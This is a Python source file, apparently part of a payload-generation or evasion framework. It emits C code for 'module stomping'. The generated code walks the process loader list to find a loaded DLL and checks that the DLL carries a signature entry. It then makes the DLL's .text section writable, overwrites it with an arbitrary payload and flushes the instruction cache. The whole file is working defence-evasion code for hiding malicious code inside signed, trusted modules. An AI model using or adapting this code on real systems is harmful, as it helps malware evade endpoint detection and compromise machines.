class _module_stomp:
    def __init__(self):
        self.name = "module-stomp"
        self.desc = "Module Stomp copies code into .text of signed DLL"

    def gen_header(self):
        return "int _stomp_module(const char* target_dll, void* payload, unsigned long payload_size);"

    def gen_helpers(self):
        return """
static void* _find_module_by_name(const char* dll_name) {
    #if defined(_WIN64)
    void* peb = (void*)__readgsqword(0x60);
    #else
    void* peb = (void*)__readfsdword(0x30);
    #endif

    if (!peb) return 0;

    void** ldr_ptr = (void**)((unsigned char*)peb + 0x18);
    void* ldr = *ldr_ptr;
    if (!ldr) return 0;

    void** list_ptr = (void**)((unsigned char*)ldr + 0x20);
    void* list_head = *list_ptr;
    void** entry = (void**)list_head;

    while (entry && entry != (void**)list_head) {
        void* base = *(void**)((unsigned char*)entry + 0x20);

        void** name_ptr = (void**)((unsigned char*)entry + 0x40);
        void* name_buf = *name_ptr;
        if (!name_buf) {
            entry = *(void***)entry;
            continue;
        }

        char cmp_name[256];
        unsigned char* src = (unsigned char*)name_buf;
        int i = 0;
        while (src[i] && i < 255) {
            cmp_name[i] = (char)src[i];
            i++;
        }
        cmp_name[i] = 0;

        char check_len = 0;
        while (dll_name[check_len]) check_len++;

        int match = 1;
        for (int j = 0; j <= check_len; j++) {
            if (cmp_name[j] != dll_name[j]) {
                match = 0;
                break;
            }
        }

        if (match) return base;

        entry = *(void***)entry;
    }

    return 0;
}

static unsigned char* _find_text_in_module(void* module_base, unsigned long* out_size) {
    unsigned char* base = (unsigned char*)module_base;
    unsigned int dos_sig = *(unsigned int*)base;
    if (dos_sig != 0x5A4D) return 0;

    unsigned int nt_offset = *(unsigned int*)(base + 0x3C);
    if (nt_offset > 1024) return 0;

    unsigned char* nt_hdr = base + nt_offset;
    unsigned int nt_sig = *(unsigned int*)nt_hdr;
    if (nt_sig != 0x4550) return 0;

    unsigned short num_sections = *(unsigned short*)(nt_hdr + 6);
    unsigned char* sec_hdr = nt_hdr + 24 + 96;

    for (unsigned short i = 0; i < num_sections; i++) {
        unsigned char* current_sec = sec_hdr + (i * 40);

        if (current_sec[0] == '.' && current_sec[1] == 't' &&
            current_sec[2] == 'e' && current_sec[3] == 'x' &&
            current_sec[4] == 't') {

            unsigned long va = *(unsigned int*)(current_sec + 12);
            *out_size = *(unsigned int*)(current_sec + 8);
            return base + va;
        }
    }

    return 0;
}

static int _has_valid_signature(void* module_base) {
    unsigned char* base = (unsigned char*)module_base;
    unsigned int dos_sig = *(unsigned int*)base;
    if (dos_sig != 0x5A4D) return 0;

    unsigned int nt_offset = *(unsigned int*)(base + 0x3C);
    unsigned char* nt_hdr = base + nt_offset;

    unsigned int cert_rva = *(unsigned int*)(nt_hdr + 0x98);
    return cert_rva != 0;
}
"""

    def gen_code(self):
        return """
int _stomp_module(const char* target_dll, void* payload, unsigned long payload_size) {
    if (!target_dll || !payload || !payload_size) return 0;

    void* module_base = _find_module_by_name(target_dll);
    if (!module_base) return 0;

    if (!_has_valid_signature(module_base)) return 0;

    unsigned long text_size = 0;
    unsigned char* text_ptr = _find_text_in_module(module_base, &text_size);
    if (!text_ptr || !text_size) return 0;

    if (payload_size > text_size) return 0;

    DWORD old_protect = 0;
    if (!VirtualProtect(text_ptr, text_size, PAGE_EXECUTE_READWRITE, &old_protect))
        return 0;

    CopyMemory(text_ptr, payload, payload_size);

    DWORD tmp_protect = 0;
    VirtualProtect(text_ptr, text_size, old_protect, &tmp_protect);

    typedef int (NTAPI *fn_flush)(void*, void*, unsigned long);
    fn_flush flush_fn = (fn_flush)GetProcAddress(GetModuleHandleA("ntdll.dll"), "NtFlushInstructionCache");
    if (flush_fn) flush_fn((void*)-1, text_ptr, payload_size);

    return 1;
}
"""
